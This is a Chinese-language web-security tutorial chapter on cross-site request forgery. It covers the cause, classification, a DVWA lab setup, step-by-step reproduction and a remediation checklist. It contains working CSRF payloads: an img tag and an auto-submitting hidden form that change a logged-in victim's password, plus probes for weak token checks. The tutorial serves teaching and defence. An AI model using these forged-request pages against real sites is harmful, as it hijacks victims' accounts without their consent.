CSRF
========================================

本节导学
----------------------------------------
本节讲跨站请求伪造：攻击者不需要看到响应，只需要让受害者的浏览器"替他发一条请求"。学完你应当能判断一个敏感操作是否可被伪造、写出一个最小恶意页面完成复现、说清 CSRF token 与 SameSite 各自堵住了哪条路，并给出可落地的修复清单。它与 XSS 的区别见 ``xss/index``，浏览器为什么拦不住跨站读响应见 ``xss/sop``。

原理
----------------------------------------
CSRF 的根因是浏览器的凭证携带规则：只要请求发往某个站点，浏览器就会自动带上该站点的 Cookie，不管这个请求是哪个页面发起的。类比代签：公司前台只认工牌不认笔迹，你拿到一张别人签好字的空白申请单，填上"变更收款账户"递过去，前台照样盖章——因为在你递单子的那一刻，工牌确实挂在单子上。

因果链：受害者已登录并持有会话 Cookie → 攻击页面构造一个发往目标站点的请求 → 浏览器自动附带 Cookie → 服务端只校验 Cookie 不校验意图 → 操作以受害者身份完成。注意整条链里攻击者从未读到响应，所以他只做"改变状态"的操作，不做"读取数据"的操作；想读数据要借 XSS 或 CORS 配置错误。

分类与判断
----------------------------------------
按请求形态分两类，判据是"这个敏感操作接受什么方法"：

- GET 型：操作由带参数的 GET 请求完成，例如 ``/user/delete?id=1``。判据是把该 URL 放进 ``<img src>`` 后能否生效。
- POST 型：操作只接受 POST，需要构造表单或脚本自动提交。判据是表单提交后服务端是否接受无 token 的请求体。

按利用手法分三类，判据是"我能不能在第三方页面里发出这个请求"：

- 资源包含型：用 ``<img>``、``<script>``、``<link>`` 等自动加载资源的标签发 GET。
- 表单型：用 ``<form>`` 加隐藏字段，配合自动提交脚本发 POST。
- XHR 型：只有在目标 CORS 配置过宽或存在 XSS 时才可行，因为同源策略默认禁止跨站读响应。

关键区别：CSRF 只要求"请求发出去并被执行"，不要求读到响应；JSONP 与 CORS 才是"跨站读数据"的手段。二者常被混淆，本节最后一节专门对比。

前置知识速查
----------------------------------------
Cookie 与作用域。CSRF 成立的前提是凭证自动附带：

::

    Set-Cookie: SESSION=xxx; Path=/; Domain=TARGET_DOMAIN; Secure

SameSite 属性。它是最直接的缓解手段，三档语义不同：

::

    SameSite=Strict   任何跨站请求都不带 Cookie
    SameSite=Lax      只有顶级导航的 GET 请求带 Cookie
    SameSite=None     跨站都带，但必须同时有 Secure

可以被第三方页面自动发出的请求。判据是"不需要用户点击也能触发"：

::

    <img src="URL">          <script src="URL">        <link rel=stylesheet href="URL">
    <iframe src="URL">       <form> + 自动 submit      window.open("URL")

环境准备
----------------------------------------
DVWA 的 CSRF 模块是最省事的靶场，改密码功能可以直接对照：

::

    docker run -d --name dvwa -p PORT:80 vulnerables/web-dvwa
    # 登录 admin / password，进入 CSRF 模块，难度先设 low

再准备一个"攻击者站点"，直接用本地静态文件即可，放在另一个端口上模拟跨站：

::

    python -m http.server ATTACKER_PORT
    # 通过 http://TARGET_IP:ATTACKER_PORT/evil.html 访问

要求：两个站点端口或域名不同，否则同源策略不生效，复现不出跨站效果。

分步实操
----------------------------------------
Step 1：确认敏感操作的方法与参数
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：抓一次正常的修改请求，看方法、参数与是否有 token。

::

    POST /vuln/csrf/ HTTP/1.1
    Host: TARGET
    Cookie: SESSION=xxx; security=low

    password_new=123&password_conf=123&Change=Change

应看到：没有 token 字段、也没有自定义请求头，只有 Cookie。这种情况就是 CSRF 的典型形态。

怎么判读：只要请求只靠 Cookie 认证，且参数可预测，就可尝试伪造。若存在 ``user_token`` 之类字段，进入 Step 4。

Step 2：GET 型复现
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：若操作也接受 GET，用最小标签触发。

::

    <img src="http://TARGET/vuln/csrf/?password_new=123&password_conf=123&Change=Change">

应看到：受害者打开页面时，图片加载失败（因为响应不是图片），但请求已经带着 Cookie 发出，密码被改掉。

怎么判读：受害者刷新原站页面，若需要重新登录或旧密码失效，即证明操作被执行。

坑：GET 型操作在现代框架里已少见，但"删除""启用/停用"一类按钮仍常是 GET 链接。

Step 3：POST 型复现
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：写一个自动提交的隐藏表单页面，托管在攻击者域下。

::

    <html><body>
    <form id="f" action="http://TARGET/vuln/csrf/" method="POST">
      <input name="password_new" value="123">
      <input name="password_conf" value="123">
      <input name="Change" value="Change">
    </form>
    <script>document.getElementById('f').submit()</script>
    </body></html>

应看到：受害者访问该页面后瞬时跳转或被提交，目标站点的密码被修改。若表单字段用 ``application/json``，则需要 XHR 或 ``enctype=text/plain`` 的变形。

怎么判读：用受害者 Cookie 在代理工具里对比提交前后的账户状态；或在服务端日志里确认请求来源是攻击者域。

坑：``SameSite=Lax`` 下跨站 POST 不带 Cookie，请求会失败——这正是它的价值，测试环境要先确认该属性。

Step 4：试探 token 与 SameSite
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：确认防护是真校验还是摆设。

::

    # 有无 token 都发一次，比较响应
    password_new=123&password_conf=123&Change=Change
    password_new=123&password_conf=123&Change=Change&user_token=任意值

    # token 是否与用户绑定：换成自己的 token 去伪造他人请求
    # token 是否可预测：连续取多个，观察是否递增或时间相关

应看到：带上任意 token 仍成功，说明服务端没校验；换用他人 token 成功，说明 token 未与会话绑定；token 连续递增，说明可预测。

怎么判读：三类缺陷对应三种绕过，分别是"没有校验""校验位置错（只在前端）""生成算法弱"。

坑：token 放在 Cookie 里且服务端只比对 Cookie 与参数同名值时，可用双重提交缺陷绕过——攻击者无法读 Cookie，但某些实现允许参数覆盖。

Step 5：记录与验证
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把复现要素写成可交付记录。

::

    URL、方法、参数、是否需要 token、SameSite 属性、受害者视角的前后状态对比

应看到：换一个浏览器、换一个受害账号重放，结论一致。

JSONP、CORS 与 CSRF 的区别
----------------------------------------
三者都涉及"跨站"与"请求"，但目标不同：

- CSRF：让浏览器带着凭证发请求，读不到响应，只能改状态。
- JSONP：借 ``<script>`` 加载跨站脚本，能把数据当 JS 执行回来，本质是历史遗留的跨域读手段，需要服务端返回回调包裹。
- CORS：服务端显式允许某些源读响应，配置过宽（``Access-Control-Allow-Origin`` 反射任意源且允许携带凭证）时，攻击页面能直接读数据，危害高于 CSRF。

判据：如果攻击者需要"看到返回内容"，那不是 CSRF；如果只需要"操作生效"，那就是 CSRF。

验证与判读
----------------------------------------
成功的判据：受害者已登录、攻击页面在另一源、操作确实改变了服务端状态，三条件同时满足。仅"请求发出去了"不算成功。

失败时先查三件事：请求是否带了凭证（``SameSite`` 与 ``Secure`` 影响很大）；服务端是否校验了 token 或 ``Origin``；操作本身是否是幂等的无害接口（很多"成功"其实是空操作）。

常见坑
----------------------------------------
- 用同源页面测复现：同源不算跨站，结论自然不成立。
- 以为加了 token 就安全：token 未绑定会话、可被读取、或只在前端校验都等于没有。
- 忽略 ``SameSite=Lax``：它已经挡住了大部分跨站 POST，但顶级导航的 GET 仍会带 Cookie。

练习
----------------------------------------
1. 在 DVWA 低难度完成一次改密码的 POST 型复现，记录前后状态。
2. 把难度切到 medium，观察 token 的出现位置，判断它是服务端校验还是前端校验。
3. 给目标站点加 ``SameSite=Lax``，重新测试并解释哪一步失效。
4. 综合题：目标校验 token 但不校验 ``Origin``，且 token 可通过一个 GET 接口读到，设计一条完整攻击链。

小结
----------------------------------------
CSRF 利用的是凭证自动携带与意图不校验；判据是"另一源 + 已登录 + 状态改变"。防护靠 token、SameSite、Origin 校验三者叠加。

修复清单
----------------------------------------
- 所有改变状态的接口只接受 POST/PUT/DELETE，禁止用 GET 做写操作。
- 每个敏感请求校验一次性 token，token 与会话绑定且服务端校验。
- Cookie 设置 ``SameSite=Lax`` 或 ``Strict``，敏感场景加 ``Secure``。
- 校验 ``Origin`` 或 ``Referer``，缺失时按拒绝处理。
- 关键操作（改密码、转账、加管理员）要求二次认证或验证码。
- 避免在 Cookie 中存放可被参数覆盖的凭据，防止双重提交缺陷。
- 跨域配置收紧：``Access-Control-Allow-Origin`` 不要反射任意源，不要与 ``Allow-Credentials`` 同时放开。

参考链接
----------------------------------------
- `OWASP: CSRF <https://owasp.org/www-community/attacks/csrf>`_
- `OWASP: CSRF Prevention Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html>`_
- `PortSwigger: CSRF <https://portswigger.net/web-security/csrf>`_
- `MDN: SameSite cookies <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite>`_
